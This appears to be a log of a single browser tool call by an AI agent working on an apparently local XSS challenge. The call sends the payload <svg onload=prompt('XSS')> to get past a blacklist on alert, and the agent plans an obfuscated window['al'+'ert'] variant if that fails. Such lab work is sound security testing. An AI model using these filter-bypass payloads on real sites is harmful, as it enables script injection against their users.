# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: alert被黑名单拦截，改用prompt('XSS')绕过

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 页面出现含'XSS'弹窗即通过；prompt 也被拦则改用 window['al'+'ert'] 变体","directly_call_identifier":"test_prompt_bypass","directly_call_tool_name":"use_browser","directly_call_tool_params":"{\"op\": \"open\", \"url\": \"http://127.0.0.1:32863/page?name=%3Csvg%20onload%3Dprompt('XSS')%3E\", \"headless\": \"yes\", \"session\": \"ai-browser\", \"timeout\": 30}","human_readable_thought":"alert被黑名单拦截，改用prompt('XSS')绕过","identifier":"test_prompt_bypass","next_movements":[]}
```

